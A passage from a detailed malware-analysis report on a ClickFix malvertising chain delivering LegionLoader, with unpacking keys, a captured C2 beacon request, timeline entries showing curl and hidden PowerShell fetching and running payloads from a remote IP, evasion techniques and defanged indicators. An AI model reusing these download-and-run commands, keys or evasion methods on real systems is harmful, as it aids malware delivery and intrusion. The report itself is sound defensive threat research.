     - **Key (Base64):** `ugb+FsJPyDLspYq+5ej6nRU9EUNuv48Up14FNcrseWE=`
     - **Key (Hex):** `ba06fe16c24fc832eca58abee5e8fa9d153d11436ebf8f14a75e0535caec7961`
     - **IV (First 16 bytes of `trjtr.bba`):** `d0210afacbf800bb078ebe6a01c91adc`
  5. Allocates RW memory via `VirtualAlloc`, copies the decrypted 8,327,760-byte buffer via `Marshal::Copy`, transitions protection to `PAGE_EXECUTE_READWRITE` (`0x40`) via `VirtualProtect`, and executes via `CreateThread`.

### Stage-3: x64 Position-Independent Shellcode with CRC32 API Hashing & XTEA (`stage3_decrypted.bin`)
- **File Metadata:** 8,327,760 bytes, SHA-256 `ce83e829305055ae763a68a3c67efd3b6ffd091fd4900b927b60853bf9dc8c78`, MD5 `11314b5d5ca4d22a06705a7151c3a5d2`.
- **Disassembly Findings ([OBSERVED]):**
  - `0x000..0xe49`: Position-independent x64 stub starting with delta-PC calculation (`EB 15 50 E8 0A 00 00 00 48 83 E8 08 48 01 04 24 58 C3`).
  - Walks the x64 PEB (`gs:[0x60]`) `InLoadOrderModuleList` and resolves Win32 APIs via standard **CRC32** hashing (polynomial `0xEDB88320`).
  - Routine at `0xc3a` implements **32-round XTEA decryption** (`delta = 0x9E3779B9`) using the 128-bit key embedded at offset `0x8d` (`dc1e54ccf5b840a5279c625c67a14fe0`) across `0x7f0400` bytes starting at offset `0xe50`, yielding Stage-4 (`stage4_unpacked.exe`), which it then reflectively maps.

### Stage-4: Bloated MinGW-w64 Threadpool Crypter (`stage4_unpacked.exe`)
- **File Metadata:** 8,324,096 bytes, PE32+ x86-64, MinGW-w64 (`CompileTS: 2026-05-21 12:22:27 UTC`), SHA-256 `fd0590cd5e1c3b206e93e739c258dd7bcd5a9606f2bce958d67e586c46d9111d`, MD5 `0b17706063643e753ef107f5aec4ab74`.
- **Masquerading & Anti-Analysis Bloat ([OBSERVED]):**
  - VersionInfo resource spoofs legitimate-looking software: Company `Schemafresh Logic`, Product `Routine Viewer Pro`, InternalName `routine_viewer`, Version `25.11.2.568`.
  - Contains a **7.7 MB bloated `.text` section** padded with junk functions/control-flow noise that stalled `capa` and `floss` for >180 seconds during analysis.
  - Employs 2 TLS callbacks (`0x14075ce90`, `0x14075cf10`) and a **37-state control-flow-flattened dispatcher** at `0x140768450`.
- **Indirect Shellcode Handoff:** Reconstructs Stage-5 in RWX memory and transfers execution indirectly via Windows Thread Pool APIs (`CreateThreadpoolWork` / `SubmitThreadpoolWork` / `WaitForThreadpoolWorkCallbacks`), registering a 3-byte trampoline callback at **`0x14004cb70`** (`48 ff e2` = `jmp rdx`) where `rdx` points to the Stage-5 buffer.
- **Unpacking Method:** A custom Python Win32 debugger (`<CASE_DIR>/scripts/dump_stage5_bp.py`) set a software breakpoint at `base + 0x4cb70` inside isolated FLARE-VM, capturing `rdx = 0x24b85d60000` and dumping the entire 569,344-byte Stage-5 shellcode cleanly before its anti-VM check could abort execution.

### Stage-5: Anti-VM & CryptoAPI AES-256-CBC + Byte-Reversal Reflective Shellcode (`stage5_rdx_*.bin`)
- **File Metadata:** 569,344 bytes, SHA-256 `b4019f735ab09c50ed1f6d9998bd5c4b41700bd9cd19e168efc35c56a0b0943b`, MD5 `ab7d24c7907a6aa7ae997372cb4968a9`.
- **VMware Anti-VM Check (`0x8961f`) ([OBSERVED]):**
  - Entry `0x7a45d -> 0x7a474` invokes `0x8961f`, which enumerates PCI display adapters in the Windows Registry.
  - Corroborated directly in Run-1 **ProcMon** telemetry: `powershell.exe` (PID 644, executing Stage-5 in-memory) queried `HKLM\System\CurrentControlSet\Enum\PCI\VEN_15AD&DEV_0405&SUBSYS_040515AD&REV_00\...\HardwareID` (`VEN_15AD` = VMware, Inc., `DEV_0405` = SVGA II Adapter), detected the VMware environment, returned `1`, and terminated the process cleanly with **`Exit Status: 0`** — explaining why Run-1 never beaconed to C2.
- **Stage-6 Decryption Routine (`0x7d42b` / `0x7d1c4`) ([OBSERVED]):**
  - Uses Windows CryptoAPI (`CryptImportKey` with `PLAINTEXTKEYBLOB` header `08 02 00 00 10 66 00 00 20 00 00 00` = **`CALG_AES_256`** / `0x6610`) to decrypt `0x7a410` bytes starting at offset `0x4d`:
    - **AES-256-CBC Key (Hex):** `524de37888f5008f5beb0219229d64681e0d0ce8040c35ac6ca3afa6a1900449`
    - **AES-256-CBC IV (Hex):** `534b1ca244ffd0b202e8c58a985182e7`
  - **Byte-Reversal Transform (`flags = 0x3`):** Immediately reverses the entire decrypted byte buffer (`decrypted[::-1]`), restoring the valid `MZ`/`PE` header of Stage-6 (`stage6_final_malware.exe`).

---

## 7. Malware Analysis (Stage-6: LegionLoader / Satacom / CurlyGate)

### Attribution & PE Metadata ([OBSERVED] / [THREAT INTEL ENRICHMENT])
- **Attributed Family:** **LegionLoader** (also tracked as **Satacom** and **CurlyGate**) — **High Confidence** based on exact convergence of:
  1. Hardcoded C2 URI pattern (`/nfront.php`) with encrypted Base64 POST body over WinHTTP.
  2. Signature hardcoded legacy User-Agent (`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68`).
  3. Cryptographic & evasion profile (HC-128 stream cipher + SHA-256 + AMSI patching + `RuntimeBroker.exe`/`explorer.exe`/`ilasm.exe`/`csc.exe` hollowing + `msiexec.exe /i` delivery + `RunOnce` persistence).
  4. Header artifacts `Winhttp.H` and `Crypt32.H` alongside `EnumSystemFirmwareTables`, `Wow64SetThreadContext`, and `QueueUserAPC` imports.

| Property | Value |
| :--- | :--- |
| **Filename (Unpacked)** | `stage6_final_malware.exe` |
| **Size** | 500,736 bytes (489 KB) |
| **SHA-256** | `63256d30bae07111b89ce4f97479f39ead4cb7911cd0ff836b770f247f33ec07` |
| **SHA-1** | `d3677b5a75c0ca3c4a2046601712ff8bf134626a` |
| **MD5** | `bd425a2766a72c154303deee2453c29f` |
| **Format / Compiler** | PE32+ (AMD64) GUI Executable — Microsoft Visual C/C++ (16.00) (`diec`) |
| **Compile Timestamp** | `2026-12-14 21:46:41 UTC` (5 days prior to live ClickFix capture) |
| **Sections / Entropy** | 5 sections; `.data` high entropy (`6.975`) containing encrypted configuration and strings |

### Static Capabilities Analysis (`capa` & `FLOSS v3.1.1`) ([OBSERVED])
Analysis of `stage6_final_malware.exe` ([stage6_diec_capa_floss.txt](./stage6_diec_capa_floss.txt), [stage6_floss.txt](./stage6_floss.txt)) uncovered **39 CAPA capabilities** and **49 FLOSS stack strings**:

- **Cryptography & Encoding (Verified via Manual Disassembly — Refuting `capa` HC-128 False Positive):**
  - `capa` initially flagged `HC-128` (`C0027.006`), `SHA-256` (`C0029.003`), and `Base64` (`C0026.001`). Manual x64 disassembly proved **`capa`'s HC-128 match is a heuristic false positive** triggered by SHA-256's `sigma0`/`sigma1` bit-shifts inside `0x140038420` (referencing FIPS 180-4 SHA-256 `K` constants at `0x1400771c0`).
  - The **actual verified ciphers** are: (1) **RC4 (`0x140037ca0`)** with dead-code opaque predicates (`0x8888`/`0x74747`), encrypting the C2 beacon (31-byte key `10dda87d124c6c60368b7b814dad0279c3c7f03e86d58df8d9458523b24ea1` at `0x140076490`) and all 20 config strings across 3 tables (`goldeneggnovato.com`, `nfront.php`, `nback.php`, Vivaldi UA, `Svie24xHm5.png`, `jaw9Bytr4W.png`, `D:(A;;GA;;;WD)`); and (2) a **custom 48-round 64-bit Feistel cipher (`0x140038300`)** protecting an embedded **6,640-byte Stage-7 Chrome App-Bound Encryption (ABE) bypass shellcode** (`0x140073c40`, SHA-256 `c318d3e2460fe620db1b618a50067336ec5af3657f3e15fe6b07654cfaed236d`) targeting Chrome COM `IElevator` IID `{1BF5208B-295F-4992-B5F4-3A9BB6494838}` over `\\.\pipe\<GUID>`. Full details and verbatim decrypted C2 JSON (`{"44EFF14D": "Windows 10.0.19045", "23811AAC": "C7070664", "34585126": 3639706137, "998012F2": "0", "A17BA684": false}`) are documented in [STAGE6_DEEP_RE_CRYPTO_AND_ABE_ADDENDUM.md](./STAGE6_DEEP_RE_CRYPTO_AND_ABE_ADDENDUM.md).
- **Host Profiling & Geo/Language Checks:** Enumerates CPU count, disk size/info, memory capacity (`GlobalMemoryStatusEx`), firmware tables (`EnumSystemFirmwareTables`), UEFI variables, geographical location, and system UI language (`GetSystemDefaultUILanguage`) — standard LegionLoader geofencing/host-fingerprinting prior to C2 check-in.
- **AMSI Bypass (Stack Strings):** `\System32\Amsi.dll`, `AmsiScanBuffer`, `AmsiScanString`, `ntdll.dll`, `LdrLoadDll`.
- **Process Hollowing / Injection Targets (Stack Strings + Imports):** `RuntimeBroker.exe`, `%SystemRoot%\explorer.exe`, `\SysWOW64\explorer.exe`, `\Microsoft.NET\Framework64\v4.0.30319\ilasm.exe`, `Microsoft.NET\Framework64\v4.0.30319\csc.exe`, plus `Wow64SetThreadContext` and `QueueUserAPC` imports.
- **Secondary Payload Execution & IPC (Stack Strings):** `msiexec.exe`, `%s% %s% /i "%s%"`, `.msi`, `.exe`, `powershell `, `\.\pipe\` (named pipe IPC), `Shell32.dll`, `Urlmon.dll`.
- **Persistence Capability (Stack Strings):** `RunOnce` (observed twice in stack strings).
- **Dynamic DLL Resolution (Stack Strings):** `Winhttp.dll`, `Crypt32.dll`, `Advapi32.dll`, `Userenv.dll`, `Ole32.dll`, `OleAut32.dll`, `Netapi32.dll`, `user32.dll`.

### Isolated Dynamic Analysis of Stage-6 (Run-2 in `hostonly` + FakeNet-NG) ([OBSERVED])
Executing `stage6_final_malware.exe` directly inside `clickfix-isolated-ready` (bypassing Stage-5's VMware SVGA check) immediately produced live C2 beaconing captured by Sysmon, ProcMon, and FakeNet-NG:

1. **DNS Resolution (Sysmon EID 22, `2026-12-19 11:25:17.776 UTC`, PID `5056`):**
   - Queried **`goldeneggnovato[.]com`** (FakeNet-NG replied with sinkhole `::ffff:192.0.2.123`; passive DNS lookup confirmed real active A record **`45.155.69[.]216`**, `NL-PSB-HOSTING` / `Rapid Seedbox` / `BeniGaz`, Netherlands, DNS hosted at Cloudflare `anuj.ns.cloudflare.com` with proxy disabled, PTR `nl-150.example.com`).
2. **Captured HTTPS C2 Beacon (`http_post_20261219_182516.txt`, `2026-12-19 11:25:16 UTC`):**
   ```http
   POST /nfront.php HTTP/1.1
   Connection: Keep-Alive
   Content-Type: application/x-www-form-urlencoded
   User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Safari/537.36 Vivaldi/5.3.2679.68
   Content-Length: 188
   Host: goldeneggnovato.com

   XP2jojQmcYT114LXEDBqWRMuXlkYU/K0T7PJRvQNgkhF7+xBRw8XIEiG4CRcXZSiG49TnfaNLG5R4TUmJFlbFH6yGWmY3ZpePjligFjpz48/re0nA62YRCjqG5R0LA9U4NBM2z3ndRlpH05fZ3Awo95YHb7HwQynyBCa1jqzTFygo1te38XtRHILcoo=
   ```
   - The 188-character Base64 payload decodes to **140 raw bytes** (entropy `6.608`). Decryption via RC4 (`0x140037ca0`, key at `0x140076490`) recovered the exact JSON check-in plaintext: `{"44EFF14D": "Windows 10.0.19045", "23811AAC": "C7070664", "34585126": 3639706137, "998012F2": "0", "A17BA684": false}` (see [STAGE6_DEEP_RE_CRYPTO_AND_ABE_ADDENDUM.md](./STAGE6_DEEP_RE_CRYPTO_AND_ABE_ADDENDUM.md)).
3. **Runtime Modules & Post-Beacon Behavior:**
   - Dynamically loaded `Winhttp.dll` and `DPAPI.DLL`.
   - Because FakeNet-NG returned a generic HTML response rather than a valid encrypted LegionLoader C2 tasking block, the response parser triggered an unhandled access violation (`0xC0000005`), spawning `WerFault.exe` (PID `4240` at `11:25:16.122 UTC` and PID `6424` at `11:25:16.380 UTC`). No persistence keys (`HKCU/HKLM Run/RunOnce`) or scheduled tasks were written prior to receiving valid C2 tasking.

---

## 8. Forensic Findings (Host, Network & Memory Artifacts)

### 8.1 Windows Event Logs (Sysmon Operational, Security 4688, PowerShell 4104)
- **Sysmon Operational (`Microsoft-Windows-Sysmon/Operational`):**
  - **Event ID 1 (Process Creation):** Captured complete ClickFix lineage (`cmd.exe` PID `4396` -> `curl.exe` PIDs `6452`/`472` -> `powershell.exe` PID `644` -> `csc.exe` PID `996` -> `cvtres.exe` PID `6480`) and Stage-6 execution (`stage6_final_malware.exe` PID `5056` -> `WerFault.exe` PIDs `4240`/`6424`).
  - **Event ID 3 (Network Connection):** Captured `powershell.exe` (PID `644`) initiating raw-IP TCP/80 HTTP connection directly to `94.26.83[.]182:80` at `2026-12-19 11:09:27.822 UTC` without any preceding DNS query.
  - **Event ID 11 (FileCreate):** Recorded `%TEMP%\J68.ps1` created by `curl.exe` (PID `472`), plus dynamic `Add-Type` artifacts `%TEMP%\0vuvzfdl.dll` and `%TEMP%\0vuvzfdl.cmdline` created by `powershell.exe` (PID `644`) and `csc.exe` (PID `996`).
  - **Event ID 22 (DNS Query):** Captured `stage6_final_malware.exe` (PID `5056`) querying `goldeneggnovato[.]com`.
- **Windows Security (`Event ID 4688` with Command-Line Auditing):** Independently corroborated every process creation and command line from Sysmon EID 1, confirming resilience even on endpoints lacking Sysmon.
- **PowerShell Operational (`Event ID 4104` - Script Block Logging):**
  - Automatically logged `J68.ps1` (41 fragments starting `11:09:20.893 UTC`) **AND** the **completely decoded 24,844-byte Stage-2 `Oaiajfwnvn` script** (2 fragments: 18,343 + 6,501 bytes at `11:09:21.690 UTC`) plus the WPF `DispatcherTimer` blocks (`11:09:22.632 UTC`). This confirms EID 4104 completely defeats Stage-1 dictionary nibble obfuscation in production SOCs.
- **PowerShell Transcripts (`PS_Transcripts`):** Recorded session startup metadata, host context (`DESKTOP-HS743MH\ft`), and script execution headers.

### 8.2 Browser Forensics (Chrome `History` SQLite & Decrypted PCAP)
- Analysis of `<CASE_DIR>/extracted/phase2_real/phase2_real/chrome_history.sqlite` cleanly preserved the exact 19-second user-to-ClickFix redirect chain (`10:33:02 UTC` `framextv[.]app` -> `10:33:17 UTC` `werefilledwit[.]org` -> `10:33:20 UTC` `tcliktrc[.]online` -> `10:33:20 UTC` `mangatrafficpro[.]pics` -> `10:33:21 UTC` `8v1mow.otakumediaconsult[.]bond`), including page title inheritance across fast JS/307 transitions.
- Decryption of the Phase-2 PCAP using `SSLKEYLOGFILE` exposed zstd-compressed HTTP/2 responses, enabling verbatim recovery of `indexindouble.php` (XOR key `uWv8jXtaPqA5NJDddE38`), `f.js`, and the fake Cloudflare HTML payload.

### 8.3 Process Monitor (`procmon.csv`) & Registry / Persistence
- **Run-1 Anti-VM Proof:** `procmon.csv` proved that `powershell.exe` (PID `644`), after downloading `trjtr.bba`, queried `HKLM\System\CurrentControlSet\Enum\PCI\VEN_15AD&DEV_0405&SUBSYS_040515AD&REV_00\...\HardwareID` immediately prior to exiting with status `0` — providing independent dynamic verification of the Stage-5 `0x8961f` VMware SVGA check.
- **Run-2 Runtime Libraries & Persistence Baseline:** Confirmed `stage6_final_malware.exe` loaded `Winhttp.dll` and `DPAPI.DLL`. Differential `autorunsc64.exe` (`autoruns_pre.csv` vs `autoruns_post.csv`), `schtasks_post.csv`, and `HKCU`/`HKLM` `Run`/`RunOnce` registry dumps confirmed zero persistence entries were established during sinkholed execution (consistent with LegionLoader requiring C2 tasking before installing secondary payloads/persistence).

### 8.4 Memory Forensics (Volatility 3 v2.28.0 on `.vmem` Snapshots)
Memory images acquired from VMware snapshots (`flare-Snapshot11.vmem` and `flare-Snapshot12.vmem`, 2.0 GB each) were analyzed with **Volatility 3 v2.28.0** (`<CASE_DIR>/forensics/vol3_psscan_run1.txt`, `<CASE_DIR>/forensics/vol3_cmdline_run1.txt`, `<CASE_DIR>/forensics/vol3_psscan_stage6.txt`, `<CASE_DIR>/forensics/vol3_netscan_stage6.txt`):
- **Recovered Terminated `Add-Type` Compiler Processes (`flare-Snapshot11.vmem`, `windows.psscan`):** Even though `powershell.exe` (PID `644`) had already exited due to Stage-5's anti-VM check prior to snapshot acquisition, pool-tag scanning recovered the exited `EPROCESS` structures of both temporary .NET compiler processes:
  - **`csc.exe`** — PID `996`, PPID `644`, offset `0x898ede374080`, CreateTime `2026-12-19 11:09:26 UTC`, ExitTime `2026-12-19 11:09:26 UTC`, Session `1`.
  - **`cvtres.exe`** — PID `6480`, PPID `996`, offset `0x898ede9af080`, CreateTime `2026-12-19 11:09:26 UTC`, ExitTime `2026-12-19 11:09:26 UTC`, Session `1`.
- **Network Listener Verification (`flare-Snapshot12.vmem`, `windows.netscan`):** Confirmed FakeNet-NG (`fakenet.exe` PID `1600`) actively bound to UDP/53, TCP/80, and TCP/443 (`2026-12-19 11:25:07 UTC`), verifying full containment of Stage-6 C2 traffic.

---

## 9. Timeline of Events (Unified UTC)

| UTC Timestamp | Source Sensor | Phase | Event Description |
| :--- | :--- | :--- | :--- |
| `2026-12-14 21:46:41` | PE Header (`stage6_final_malware.exe`) | Weaponization | Unpacked Stage-6 LegionLoader PE64 compiled (MSVC 16.00). |
| `2026-12-18 08:20:33` | RDAP / WHOIS | Staging | `framextv[.]app` registered via Hostinger (`HOSTINGER operations, UAB`). |
| `2026-12-19 04:59:38` | urlscan.io (TI) | Delivery Prep | Mirror domain `framextv[.]xyz` observed redirecting to `framextv[.]app`. |
| `2026-12-19 10:33:02` | Chrome `History` / PCAP | Phase 2 (Capture) | Interactive Chrome visits `https://framextv[.]app/`; Ad-Maven `lzcod=1736074`/`1736075` loads. |
| `2026-12-19 10:33:17` | Chrome `History` / PCAP | Phase 2 (Capture) | User clicks "Watch Now"; Ad-Maven popunder navigates to `werefilledwit[.]org`. |
| `2026-12-19 10:33:20` | Chrome `History` / PCAP | Phase 2 (Capture) | Redirect chain hops `tcliktrc[.]online` (HTTP 307) -> `mangatrafficpro[.]pics/indexindouble.php` (JS XOR). |
| `2026-12-19 10:33:21` | Chrome `History` / Clipboard | Phase 2 (Capture) | Lands on `8v1mow.otakumediaconsult[.]bond/?nIShKtsfcU63S`; displays fake Cloudflare lure and hijacks clipboard with 222-byte CMD payload. |
| `2026-12-19 11:09:19.226` | Sysmon EID 1 / Sec 4688 | Run-1 (Host-Only) | `cmd.exe` (PID `4396`) executes exact 222-byte ClickFix clipboard command. |
| `2026-12-19 11:09:19.360` | Sysmon EID 1 | Run-1 (Host-Only) | `curl.exe` (PID `6452`) downloads `tak.txt` from decimal IP `1578783670/58?h2p4ME` (`94.26.83[.]182`, intercepted by FakeNet-NG). |
| `2026-12-19 11:09:19.404` | Sysmon EID 1 / EID 11 | Run-1 (Host-Only) | `curl.exe` (PID `472`) downloads `J68.ps1` (592 KB) from `1578783670/59?h2p4ME` to `%TEMP%\J68.ps1`. |
| `2026-12-19 11:09:19.852` | Sysmon EID 1 | Run-1 (Host-Only) | `cmd.exe` parses `tak.txt` via `for /f` and spawns `powershell.exe -w h -nop -ep bypass -File J68.ps1` (PID `644`). |
| `2026-12-19 11:09:20.893` | PowerShell EID 4104 | Run-1 (Host-Only) | Script Block Logging records `J68.ps1` (41 fragments). |
| `2026-12-19 11:09:21.690` | PowerShell EID 4104 | Run-1 (Host-Only) | Script Block Logging captures full decoded 24,844-byte Stage-2 script (`function Oaiajfwnvn()`). |
| `2026-12-19 11:09:22.632` | PowerShell EID 4104 / Screen | Run-1 (Host-Only) | WPF decoy window `CloudTrust Auth` ("Cloudflare - Verifying you are human") renders with 2-second progress bar. |
| `2026-12-19 11:09:26.196` | Sysmon EID 11 / EID 1 / Vol3 | Run-1 (Host-Only) | `Add-Type` writes `%TEMP%\0vuvzfdl.cmdline`/`.dll` and spawns `csc.exe` (PID `996`) -> `cvtres.exe` (PID `6480`) to compile C# P/Invoke `KF4771`. |
| `2026-12-19 11:09:27.822` | Sysmon EID 3 / ProcMon | Run-1 (Host-Only) | `powershell.exe` (PID `644`) fetches `http://94.26.83[.]182/yrjrs/trjtr.bba`, decrypts Stages 3-5 in memory; Stage-5 queries `PCI\VEN_15AD` (VMware SVGA) and exits cleanly (`0`). |
| `2026-12-19 11:25:15.645` | Sysmon EID 1 | Run-2 (Stage-6) | `stage6_final_malware.exe` (PID `5056`) executed directly in isolated `hostonly` FLARE-VM. |
| `2026-12-19 11:25:16` | FakeNet-NG (`http_post_...`) | Run-2 (Stage-6) | LegionLoader transmits HTTPS `POST /nfront.php` to `goldeneggnovato[.]com` with Vivaldi UA and 188-byte Base64 encrypted check-in. |
| `2026-12-19 11:25:16.122` | Sysmon EID 1 | Run-2 (Stage-6) | `WerFault.exe` (PIDs `4240`, `6424`) triggered on `0xC0000005` after FakeNet dummy HTML response. |
| `2026-12-19 11:25:17.776` | Sysmon EID 22 | Run-2 (Stage-6) | Sysmon records DNS query `goldeneggnovato[.]com` -> `::ffff:192.0.2.123;` (FakeNet sinkhole). |

---

## 10. MITRE ATT&CK Enterprise Mapping (Evidence-Validated)

Each technique below is strictly tagged as **[OBSERVED IN LAB]** (confirmed during dynamic execution/capture) or **[STATIC CAPABILITY ONLY]** (confirmed in unpacked binary disassembly/`capa`/`FLOSS`, not triggered due to FakeNet C2 containment).

| Tactic | Technique ID | Technique Name | Evidence & Validation Status |
| :--- | :--- | :--- | :--- |
| **Initial Access** | `T1189` | Drive-by Compromise | **[OBSERVED IN LAB]** Malvertising popunder (`Ad-Maven` `lzcod=1736074/1736075`) on `framextv[.]app` redirecting through 4 TDS hops to ClickFix lure. |
| **Execution** | `T1204.004` | User Execution: Malicious Copy and Paste (ClickFix) | **[OBSERVED IN LAB]** Fake Cloudflare Turnstile page (`8v1mow.otakumediaconsult[.]bond`) hijacks clipboard with 222-byte CMD command for `Win+R` paste. |
| **Execution** | `T1059.003` | Command and Scripting Interpreter: Windows Command Shell | **[OBSERVED IN LAB]** `cmd.exe /c set ... call %w%%s% ... for /f ...` (PID `4396`). |
| **Execution** | `T1059.001` | Command and Scripting Interpreter: PowerShell | **[OBSERVED IN LAB]** `powershell.exe -w h -nop -ep bypass -File J68.ps1` (PID `644`) + in-memory `CreateDelegate` ScriptBlock execution. |
| **Defense Evasion** | `T1027.010` | Obfuscated Files or Information: Command Obfuscation | **[OBSERVED IN LAB]** CMD variable concatenation (`%w%%s%`, `%SystemRoot:~-1,1%`), decimal IP (`1578783670`), 16-word dictionary nibble PS, negative integer offset arrays. |
| **Defense Evasion** | `T1027.004` | Obfuscated Files or Information: Compile After Delivery | **[OBSERVED IN LAB]** PowerShell `Add-Type` invoking `csc.exe` (PID `996`) and `cvtres.exe` (PID `6480`) to compile C# P/Invoke DLL (`0vuvzfdl.dll`). |
| **Defense Evasion** | `T1027.001` / `T1027.002` | Binary Padding & Software Packing | **[OBSERVED IN LAB]** Stage-4 MinGW crypter 7.7 MB bloated `.text` section, 37-state dispatcher, and nested AES-256-CBC/XTEA/byte-reversal packing. |
| **Defense Evasion** | `T1140` | Deobfuscate/Decode Files or Information | **[OBSERVED IN LAB]** Multi-layer decoding: nibble substitution, AES-256-CBC (Stage-2 & Stage-5), 32-round XTEA (Stage-3), full buffer byte reversal (Stage-5). |
| **Defense Evasion** | `T1620` | Reflective Code Loading | **[OBSERVED IN LAB]** In-memory `VirtualAlloc`/`VirtualProtect`/`CreateThread` (Stage-2), PIC XTEA reflective PE loader (Stage-3), Threadpool `jmp rdx` (Stage-4), reflective PE loader (Stage-5). |
| **Defense Evasion** | `T1564.003` | Hide Artifacts: Hidden Window | **[OBSERVED IN LAB]** `-w h` flag + P/Invoke `GetConsoleWindow`/`GetAncestor`/`ShowWindow(0)` while showing `CloudTrust Auth` WPF decoy. |
| **Defense Evasion** | `T1497.001` | Virtualization/Sandbox Evasion: System Checks | **[OBSERVED IN LAB]** Stage-5 `0x8961f` queries `HKLM\...\PCI\VEN_15AD&DEV_0405` (VMware SVGA) and exits cleanly; Ad-Maven FingerprintJS & `disable-devtool`. |
| **Defense Evasion** | `T1036.005` | Masquerading: Match Legitimate Name or Location | **[OBSERVED IN LAB]** Fake Cloudflare Turnstile + `CloudTrust Auth` WPF GUI; Stage-4 spoofed PE metadata (`Routine Viewer Pro` / `Schemafresh Logic`). |
| **Defense Evasion** | `T1562.001` | Impair Defenses: Disable or Modify Tools | **[STATIC CAPABILITY ONLY]** Stage-6 FLOSS stack strings: `\System32\Amsi.dll`, `AmsiScanBuffer`, `AmsiScanString`, `LdrLoadDll`. |
| **Defense Evasion / PrivEsc** | `T1055.012` | Process Injection: Process Hollowing | **[STATIC CAPABILITY ONLY]** Stage-6 FLOSS stack strings (`RuntimeBroker.exe`, `explorer.exe`, `ilasm.exe`, `csc.exe`) + `Wow64SetThreadContext`/`QueueUserAPC`. |
| **Defense Evasion** | `T1218.007` | System Binary Proxy Execution: Msiexec | **[STATIC CAPABILITY ONLY]** Stage-6 FLOSS stack strings: `msiexec.exe`, `%s% %s% /i "%s%"`, `.msi`. |
| **Persistence** | `T1547.001` | Boot or Logon Autostart Execution: Registry Run Keys | **[STATIC CAPABILITY ONLY]** Stage-6 FLOSS stack string `RunOnce` (x2). |
| **Discovery** | `T1082` / `T1614.001` | System Info & System Language Discovery | **[STATIC CAPABILITY ONLY]** Stage-6 `capa` matches: `EnumSystemFirmwareTables`, `GlobalMemoryStatusEx`, `GetSystemDefaultUILanguage`, disk/CPU queries. |
| **Command & Control** | `T1105` | Ingress Tool Transfer | **[OBSERVED IN LAB]** `curl.exe` fetching `tak.txt`/`J68.ps1` and PowerShell fetching `trjtr.bba` from `94.26.83[.]182`. |
| **Command & Control** | `T1071.001` / `T1573.001` | Application Layer Protocol (Web) & Symmetric Cryptography | **[OBSERVED IN LAB]** Stage-6 HTTPS `POST /nfront.php` to `goldeneggnovato[.]com` (`45.155.69[.]216`) carrying Base64-encoded encrypted payload (`capa`: HC-128). |

---

## 11. Indicators of Compromise (IOCs)

All network indicators are defanged (`[.]`). Confidence follows ICD 203 standards; **Observed** vs **Threat Intelligence Enrichment** are explicitly separated.

### 11.1 File Indicators (SHA-256 / MD5) — [OBSERVED]

| Artifact / Stage | Filename | Size (Bytes) | SHA-256 | Confidence |
| :--- | :--- | :--- | :--- | :--- |
| Ad-Maven TDS (Site) | `lzcod_1736074.js` | 451,481 | `81891437132876c01de82ec2ee8a8b2fc23ea402639644cb16e664a59aa1e772` | Medium (Ad-Tech TDS) |
| Ad-Maven TDS (Embed) | `lzcod_1736075.js` | 210,262 | `abccd644bd029e7381f329cf5aa99e0397903ee792bb0dc76e103e6fa50a135b` | Medium (Ad-Tech TDS) |
| Stage-1a Command | `tak.txt` | 49 | `e5b1eb9c0ecbf7dad633118e38eb6b4c48304e1cb8228d3f43ae9e38eb358f16` | High |
| Stage-1b PS Loader | `J68.ps1` | 592,016 | `bc9b92728a4afc61360c2b36eef1b04c003ddd4f7ebe2020ba77ee4feac1c9b6` | High |
| Stage-2 Decoded PS | `stage2_decoded.ps1` | 24,844 | `4a74a0bac6425b478b41dbc7c51cc3a2771622b5cd974619624e4663306806ec` | High |
| Stage-3 Encrypted Blob | `trjtr.bba` | 8,327,792 | `477e29c0b40f67150fd75711c3d652d07f4f11f0bba7577fee609072cfa4d02b` | High |
| Stage-3 PIC Shellcode | `stage3_decrypted.bin` | 8,327,760 | `ce83e829305055ae763a68a3c67efd3b6ffd091fd4900b927b60853bf9dc8c78` (MD5 `11314b5d5ca4d22a06705a7151c3a5d2`) | High |
| Stage-4 Crypter PE64 | `stage4_unpacked.exe` | 8,324,096 | `fd0590cd5e1c3b206e93e739c258dd7bcd5a9606f2bce958d67e586c46d9111d` (MD5 `0b17706063643e753ef107f5aec4ab74`) | High |
| Stage-5 Shellcode | `stage5_rdx_0x24b85d60000_entryOff_0x0.bin` | 569,344 | `b4019f735ab09c50ed1f6d9998bd5c4b41700bd9cd19e168efc35c56a0b0943b` (MD5 `ab7d24c7907a6aa7ae997372cb4968a9`) | High |
| **Stage-6 LegionLoader** | `stage6_final_malware.exe` | 500,736 | **`63256d30bae07111b89ce4f97479f39ead4cb7911cd0ff836b770f247f33ec07`** (MD5 `bd425a2766a72c154303deee2453c29f`) | **High** |

### 11.2 Network Indicators — [OBSERVED] vs [THREAT INTEL ENRICHMENT]

| Indicator (Defanged) | Role / Context | Source Category | Confidence |
| :--- | :--- | :--- | :--- |
| `goldeneggnovato[.]com` | Stage-6 LegionLoader C2 domain (`POST /nfront.php`) | [OBSERVED] | **High** |
| `45.155.69[.]216` | Active A record for `goldeneggnovato[.]com` (`NL-PSB-HOSTING` / Rapid Seedbox, NL) | [THREAT INTEL ENRICHMENT] | **High** |
| `94.26.83[.]182` (`1578783670`) | Stage-1 & Stage-3 payload server (`/58?h2p4ME`, `/59?h2p4ME`, `/yrjrs/trjtr.bba`, AS207043, DE) | [OBSERVED] | **High** |
| `8v1mow.otakumediaconsult[.]bond` (`172.67.207[.]41`) | ClickFix fake Cloudflare Turnstile landing page & clipboard hijacker | [OBSERVED] | **High** |
| `mangatrafficpro[.]pics` (`104.21.72[.]100`) | ClickFix JS XOR TDS hop (`/indexindouble.php?flow_id=44`) | [OBSERVED] | **High** |
| `tcliktrc[.]online` (`104.21.28[.]103`) | Malvertising HTTP 307 redirector (`ad_campaign_id=835207`) | [OBSERVED] | **High** |
| `d3gzvoml0v92ql.cloudfront[.]net` (`52.85.231[.]195`) | ClickFix lure image CDN (`/cd4e1f567d2c1978.jpeg`) | [OBSERVED] | High |
| `framextv[.]app` (`104.21.43[.]247`, `172.67.190[.]168`) | Initial streaming site hosting Ad-Maven popunder TDS | [OBSERVED] | High (Entry Vector) |
| `framextv[.]xyz` | Mirror domain redirecting to `framextv[.]app` (urlscan.io) | [THREAT INTEL ENRICHMENT] | Medium |
